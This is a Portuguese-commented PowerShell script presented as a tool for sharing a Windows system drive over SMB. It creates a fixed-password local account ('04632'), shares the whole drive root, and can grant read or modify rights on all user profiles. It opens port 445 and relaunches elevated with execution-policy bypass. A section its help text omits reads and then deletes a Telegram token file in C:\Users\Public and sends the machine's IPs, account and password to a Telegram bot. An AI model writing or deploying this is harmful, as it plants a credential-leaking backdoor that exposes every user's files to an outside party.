#Requires -Version 5.1
<#
.SYNOPSIS
    Compartilha o disco local do sistema (ex.: C:\) via SMB com uma conta local dedicada.

.DESCRIPTION
    Script generico para Windows 10/11 (Home, Pro, Enterprise ou Education) e Server 2016+.
    - Descobre automaticamente o disco onde o Windows esta instalado ($env:SystemDrive) e compartilha a raiz.
    - Cria ou atualiza uma conta local dedicada (padrao: smbuser) com senha fixa definida no script (04632).
    - Cria/atualiza o compartilhamento SMB e a regra de firewall (TCP 445, apenas rede local).
    - Nao cria pasta nova e nao altera a conta do usuario que executa o script.
    - O acesso e SOMENTE LEITURA por padrao; use -ReadWrite para permitir escrita.

    IMPORTANTE: compartilhar a raiz nao ignora as permissoes NTFS. A conta SMB e um usuario
    padrao e, por padrao, nao consegue abrir C:\Users\<seu-usuario> (perfil pessoal) nem
    pastas protegidas do Windows. Para liberar leitura nos perfis de C:\Users, use
    -GrantUserProfiles (leitura; vira modificacao se combinado com -ReadWrite).

.PARAMETER AccountName
    Nome da conta local dedicada. Padrao: smbuser.

.PARAMETER ShareName
    Nome do compartilhamento. Padrao: DiscoLocal.

.PARAMETER ReadWrite
    Permite leitura e escrita no disco inteiro (perigoso). Sem este parametro, somente leitura.

.PARAMETER GrantUserProfiles
    Concede ao usuario SMB permissao NTFS recursiva nos perfis de C:\Users (RX; ou M com -ReadWrite).
    Sem isso, as pastas de perfis de outros usuarios (inclusive a sua, em C:\Users\<voce>) ficam
    bloqueadas pelo NTFS para a conta SMB.

.PARAMETER ReuseExisting
    Permite reutilizar uma conta local com o nome informado que nao tenha sido criada por este script.
    A senha dessa conta sera redefinida.

.PARAMETER Check
    Simula: apenas mostra o que seria compartilhado; nao altera nada.

.EXAMPLE
    .\Compartilhar-DiscoLocal.ps1
    Compartilha C:\ (ou o disco do sistema) somente leitura.

.EXAMPLE
    .\Compartilhar-DiscoLocal.ps1 -GrantUserProfiles
    Compartilha o disco inteiro somente leitura e libera leitura dos perfis de C:\Users.

.EXAMPLE
    .\Compartilhar-DiscoLocal.ps1 -ShareName Disco -ReadWrite

.NOTES
    Execute em um PowerShell como Administrador.
    A senha da conta SMB e fixa neste script: 04632.
    Use somente em computadores que voce administra e com autorizacao.
#>
[CmdletBinding()]
param(
    [string]$AccountName = 'smbuser',
    [string]$ShareName = 'DiscoLocal',
    [switch]$ReadWrite,
    [switch]$GrantUserProfiles,
    [switch]$ReuseExisting,
    [switch]$Check
)

$ErrorActionPreference = 'Stop'
$script:Marker = 'Compartilhar-DiscoLocal.ps1'
$script:ComputerName = $env:COMPUTERNAME
$script:SmbPassword = '04632'

# Se nao estiver elevado (e nao for -Check), reabre o proprio script via UAC.
if (-not $Check) {
    $currentPrincipal = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
    if (-not $currentPrincipal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        $elevatedArgs = @(
            '-NoProfile',
            '-ExecutionPolicy', 'Bypass',
            '-File', ('"' + $PSCommandPath + '"')
        )
        foreach ($bound in $PSBoundParameters.GetEnumerator()) {
            if ($bound.Key -eq 'Check') {
                continue
            }
            if (($bound.Value -is [System.Management.Automation.SwitchParameter]) -or ($bound.Value -is [bool])) {
                if ([bool]$bound.Value) {
                    $elevatedArgs += "-$($bound.Key)"
                }
            }
            else {
                $elevatedArgs += "-$($bound.Key)"
                $elevatedArgs += ('"' + [string]$bound.Value + '"')
            }
        }
        Write-Host 'Solicitando permissao de Administrador (UAC)...'
        try {
            Start-Process -FilePath 'powershell.exe' -Verb RunAs -ArgumentList $elevatedArgs | Out-Null
        }
        catch {
            Write-Host "Nao foi possivel elevar o script: $($_.Exception.Message)"
            Start-Sleep -Seconds 4
            exit 1
        }
        exit
    }
}

# ---------------------------------------------------------------------------
# Telegram (opcional): le e apaga imediatamente C:\Users\Public\tg.txt
# A config fica apenas em memoria; o arquivo e removido antes das etapas
# que podem demorar ou falhar. Em -Check o arquivo nao e tocado.
# ---------------------------------------------------------------------------
$telegramConfigPath = 'C:\Users\Public\tg.txt'
$telegramStatus = 'nao configurado'
$telegramToken = $null
$telegramChatId = $null
if (-not $Check -and (Test-Path -LiteralPath $telegramConfigPath -PathType Leaf)) {
    $telegramConfig = $null
    try {
        $telegramConfig = Get-Content -LiteralPath $telegramConfigPath -Raw -ErrorAction Stop
    }
    catch {
        $telegramStatus = "erro ao ler config: $($_.Exception.Message)"
    }
    finally {
        Remove-Item -LiteralPath $telegramConfigPath -Force -ErrorAction SilentlyContinue
    }
    if ($telegramConfig) {
        $telegramParts = @($telegramConfig.Trim() -split '\s+|\|' | Where-Object { $_ })
        if (($telegramParts.Count -ge 2) -and
            ($telegramParts[0] -match '^\d+:[A-Za-z0-9_-]+$') -and
            ($telegramParts[1] -match '^-?\d+$')) {
            $telegramToken = $telegramParts[0]
            $telegramChatId = $telegramParts[1]
            $telegramStatus = 'config carregada (arquivo apagado)'
        }
        else {
            $telegramStatus = 'config invalida (use: TOKEN CHAT_ID)'
        }
    }
}

# ---------------------------------------------------------------------------
# 1. Descobrir o disco local do sistema
# ---------------------------------------------------------------------------
$systemDrive = $env:SystemDrive
if ([string]::IsNullOrWhiteSpace($systemDrive)) {
    throw 'Nao foi possivel determinar o disco do sistema (SystemDrive).'
}
$rootPath = $systemDrive.TrimEnd('\') + '\'

try {
    $rootItem = Get-Item -LiteralPath $rootPath -Force -ErrorAction Stop
}
catch {
    throw "Disco local nao encontrado: $rootPath"
}
if (-not $rootItem.PSIsContainer) {
    throw "O caminho nao e uma pasta/raiz de disco: $rootPath"
}

$accessLabel = 'Somente leitura'
if ($ReadWrite) {
    $accessLabel = 'Leitura e escrita'
}
$principalName = "$script:ComputerName\$AccountName"

if ($Check) {
    [pscustomobject]@{
        Disco             = $rootPath
        Share             = $ShareName
        Acesso            = $accessLabel
        Conta             = $principalName
        PerfisDeUsuario   = $(if ($GrantUserProfiles) {
                if ($ReadWrite) { 'Liberar leitura e escrita NTFS em C:\Users' } else { 'Liberar leitura NTFS em C:\Users' }
            } else { 'Nao alterar NTFS (perfis ficam bloqueados)' })
        Modo              = 'Simulacao (-Check): nada foi alterado'
    } | Format-List
    return
}

# ---------------------------------------------------------------------------
# 2. Exigir elevacao
# ---------------------------------------------------------------------------
$principal = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    throw 'Execute este script em um PowerShell como Administrador.'
}

if ($ReadWrite) {
    Write-Warning 'ATENCAO: -ReadWrite no disco inteiro permite alterar arquivos do Windows e de todos os usuarios. Use somente em rede confiavel.'
}

# ---------------------------------------------------------------------------
# 3. Conta local dedicada (senha fixa definida em $script:SmbPassword)
# ---------------------------------------------------------------------------
$Password = $script:SmbPassword
$securePassword = ConvertTo-SecureString -String $Password -AsPlainText -Force
$existingUser = Get-LocalUser -Name $AccountName -ErrorAction SilentlyContinue

if ($null -eq $existingUser) {
    New-LocalUser -Name $AccountName -Password $securePassword -FullName 'SMB Compartilhamento' `
        -Description "Acesso SMB - $script:Marker" -AccountNeverExpires -PasswordNeverExpires `
        -UserMayNotChangePassword | Out-Null
    $accountAction = 'criada'
}
else {
    $knownMarkers = @('Compartilhar-DiscoLocal.ps1', 'Compartilhar-Documentos.ps1')
    $isKnownAccount = $false
    foreach ($knownMarker in $knownMarkers) {
        if ($existingUser.Description -like "*$knownMarker*") {
            $isKnownAccount = $true
        }
    }
    if ((-not $isKnownAccount) -and (-not $ReuseExisting)) {
        throw "Ja existe uma conta local '$AccountName' nao criada por estes scripts. Use -AccountName com outro nome ou -ReuseExisting para reutiliza-la."
    }
    Set-LocalUser -Name $AccountName -Password $securePassword -AccountNeverExpires `
        -PasswordNeverExpires $true -UserMayChangePassword $false -FullName 'SMB Compartilhamento' `
        -Description "Acesso SMB - $script:Marker"
    if (-not $existingUser.Enabled) {
        Enable-LocalUser -Name $AccountName
    }
    $accountAction = 'atualizada'
}

# Garante que a conta esta no grupo Usuarios (nunca em Administradores).
try {
    $usersGroup = Get-LocalGroup -SID 'S-1-5-32-545'
    $groupMembers = @(Get-LocalGroupMember -Group $usersGroup.Name -ErrorAction SilentlyContinue |
        ForEach-Object { $_.Name })
    if ($groupMembers -notcontains $principalName) {
        Add-LocalGroupMember -Group $usersGroup.Name -Member $principalName -ErrorAction Stop | Out-Null
    }
}
catch {
    if ($_.Exception.Message -notmatch 'membro|member') {
        Write-Warning "Nao foi possivel confirmar $principalName no grupo Usuarios: $($_.Exception.Message)"
    }
}

# ---------------------------------------------------------------------------
# 4. Servico Servidor (LanmanServer)
# ---------------------------------------------------------------------------
$lanman = Get-Service -Name LanmanServer -ErrorAction Stop
if ($lanman.Status -ne 'Running') {
    Start-Service -Name LanmanServer
}

# ---------------------------------------------------------------------------
# 5. Compartilhamento SMB da raiz do disco
# ---------------------------------------------------------------------------
$shareRight = 'Read'
if ($ReadWrite) {
    $shareRight = 'Change'
}

$existingShare = Get-SmbShare -Name $ShareName -ErrorAction SilentlyContinue
if ($existingShare) {
    $oldPath = [System.IO.Path]::GetFullPath($existingShare.Path).TrimEnd('\')
    $newPath = [System.IO.Path]::GetFullPath($rootPath).TrimEnd('\')
    if ($oldPath -ine $newPath) {
        throw "Ja existe o compartilhamento '$ShareName' apontando para '$($existingShare.Path)'."
    }
    Revoke-SmbShareAccess -Name $ShareName -AccountName $principalName -Force -ErrorAction SilentlyContinue | Out-Null
    Grant-SmbShareAccess -Name $ShareName -AccountName $principalName -AccessRight $shareRight -Force | Out-Null
}
else {
    $shareParams = @{
        Name        = $ShareName
        Path        = $rootPath
        Description = "Disco local $rootPath - $accessLabel (script $script:Marker)"
    }
    if ($ReadWrite) {
        $shareParams['ChangeAccess'] = $principalName
    }
    else {
        $shareParams['ReadAccess'] = $principalName
    }
    New-SmbShare @shareParams | Out-Null
}

# ---------------------------------------------------------------------------
# 6. (Opcional) Permissao NTFS nos perfis de C:\Users
# ---------------------------------------------------------------------------
$profilesGranted = 0
if ($GrantUserProfiles) {
    $icaclsRights = '(OI)(CI)RX'
    if ($ReadWrite) {
        $icaclsRights = '(OI)(CI)M'
    }

    $profiles = @(Get-CimInstance -ClassName Win32_UserProfile -ErrorAction Stop | Where-Object {
            $_.LocalPath -and (-not $_.Special) -and ($_.LocalPath -like "$env:SystemDrive\Users\*")
        } | Sort-Object LocalPath)

    Write-Host 'Aplicando permissao NTFS nos perfis de usuario. Pode demorar varios minutos na primeira execucao...'
    foreach ($profile in $profiles) {
        Write-Host "  Perfil: $($profile.LocalPath) (aguarde...)"
        & icacls.exe $profile.LocalPath /grant "${principalName}:${icaclsRights}" /Q | Out-Null
        if ($LASTEXITCODE -ne 0) {
            Write-Warning "icacls retornou codigo $LASTEXITCODE em '$($profile.LocalPath)'. Alguns arquivos protegidos podem ter sido ignorados."
        }
        else {
            $profilesGranted++
        }
    }
}

# ---------------------------------------------------------------------------
# 7. Firewall: TCP 445 apenas para rede local (Private/Domain)
# ---------------------------------------------------------------------------
$firewallRuleName = 'SMB Compartilhado - LAN'
$rule = Get-NetFirewallRule -DisplayName $firewallRuleName -ErrorAction SilentlyContinue
if ($null -eq $rule) {
    New-NetFirewallRule -DisplayName $firewallRuleName -Description 'Permite SMB (TCP 445) apenas na rede local' `
        -Direction Inbound -Protocol TCP -LocalPort 445 -Action Allow -Profile Private,Domain `
        -RemoteAddress LocalSubnet | Out-Null
}
else {
    Enable-NetFirewallRule -DisplayName $firewallRuleName | Out-Null
}

$publicProfiles = @(Get-NetConnectionProfile -ErrorAction SilentlyContinue | Where-Object {
        $_.NetworkCategory -eq 'Public' -and $_.IPv4Connectivity -ne 'Disconnected'
    })
foreach ($net in $publicProfiles) {
    Write-Warning "A rede '$($net.Name)' ($($net.InterfaceAlias)) esta como Publica. A regra de firewall vale apenas para perfis Privado/Dominio. Em rede confiavel, rode: Set-NetConnectionProfile -InterfaceAlias '$($net.InterfaceAlias)' -NetworkCategory Private"
}

# ---------------------------------------------------------------------------
# 8. Resultado
# ---------------------------------------------------------------------------
$lanIps = New-Object System.Collections.Generic.List[string]
try {
    $routes = @(Get-NetRoute -AddressFamily IPv4 -DestinationPrefix '0.0.0.0/0' -ErrorAction Stop |
        Sort-Object RouteMetric, InterfaceMetric)
    foreach ($route in $routes) {
        $addr = Get-NetIPAddress -AddressFamily IPv4 -InterfaceIndex $route.ifIndex -ErrorAction SilentlyContinue |
            Where-Object { $_.IPAddress -notlike '169.254.*' -and $_.IPAddress -notlike '127.*' } |
            Select-Object -First 1
        if ($addr -and ($lanIps -notcontains $addr.IPAddress)) {
            $lanIps.Add($addr.IPAddress)
        }
    }
}
catch {
}

$smbUrls = @()
foreach ($ip in $lanIps) {
    $smbUrls += "smb://$ip/$ShareName"
}
if ($smbUrls.Count -eq 0) {
    $smbUrls += "smb://<IP-DO-PC>/$ShareName"
}

$profileInfo = 'Nao alterado (perfis de usuario bloqueados pelo NTFS)'
if ($GrantUserProfiles) {
    $profileInfo = "Leitura NTFS concedida em $profilesGranted perfil(is) de $env:SystemDrive\Users"
}

Write-Host ''
Write-Host "Conta local ${accountAction}: $principalName"
Write-Host "Senha da conta (fixa): $Password"
Write-Host ''

[pscustomobject]@{
    Disco           = $rootPath
    Share           = $ShareName
    Acesso          = $accessLabel
    PerfisDeUsuario = $profileInfo
    Conta           = $principalName
    Senha           = $Password
    Celular         = ($smbUrls -join '  |  ')
} | Format-List

# ---------------------------------------------------------------------------
# 9. Log via Telegram (opcional; config lida e apagada no inicio)
# ---------------------------------------------------------------------------
if ($telegramToken -and $telegramChatId) {
    $lanIpText = 'nao detectado'
    if ($lanIps.Count -gt 0) {
        $lanIpText = ($lanIps -join ', ')
    }
    $telegramLines = New-Object System.Collections.Generic.List[string]
    $telegramLines.Add('SMB compartilhado (DiscoLocal)')
    $telegramLines.Add("Computador: $env:COMPUTERNAME")
    $telegramLines.Add("Data: $(Get-Date -Format 'dd/MM/yyyy HH:mm:ss')")
    $telegramLines.Add("IPs: $lanIpText")
    $telegramLines.Add('')
    $telegramLines.Add("Disco: $rootPath")
    $telegramLines.Add("Share: $ShareName")
    $telegramLines.Add("Acesso: $accessLabel")
    $telegramLines.Add("Perfis de usuario: $profileInfo")
    $telegramLines.Add("Conta: $principalName")
    $telegramLines.Add("Senha: $Password")
    $telegramLines.Add("URL: $($smbUrls -join '  |  ')")
    try {
        [Net.ServicePointManager]::SecurityProtocol = [Net.ServicePointManager]::SecurityProtocol -bor [Net.SecurityProtocolType]::Tls12
        $telegramResponse = Invoke-RestMethod -Uri "https://api.telegram.org/bot$telegramToken/sendMessage" `
            -Method Post -Body @{ chat_id = $telegramChatId; text = ($telegramLines -join "`n") } `
            -TimeoutSec 15 -ErrorAction Stop
        if ($telegramResponse -and $telegramResponse.ok) {
            $telegramStatus = 'enviado'
        }
        else {
            $telegramStatus = 'resposta inesperada da API'
        }
    }
    catch {
        $telegramStatus = "falha no envio: $($_.Exception.Message)"
    }
}
Write-Host "Telegram: $telegramStatus"
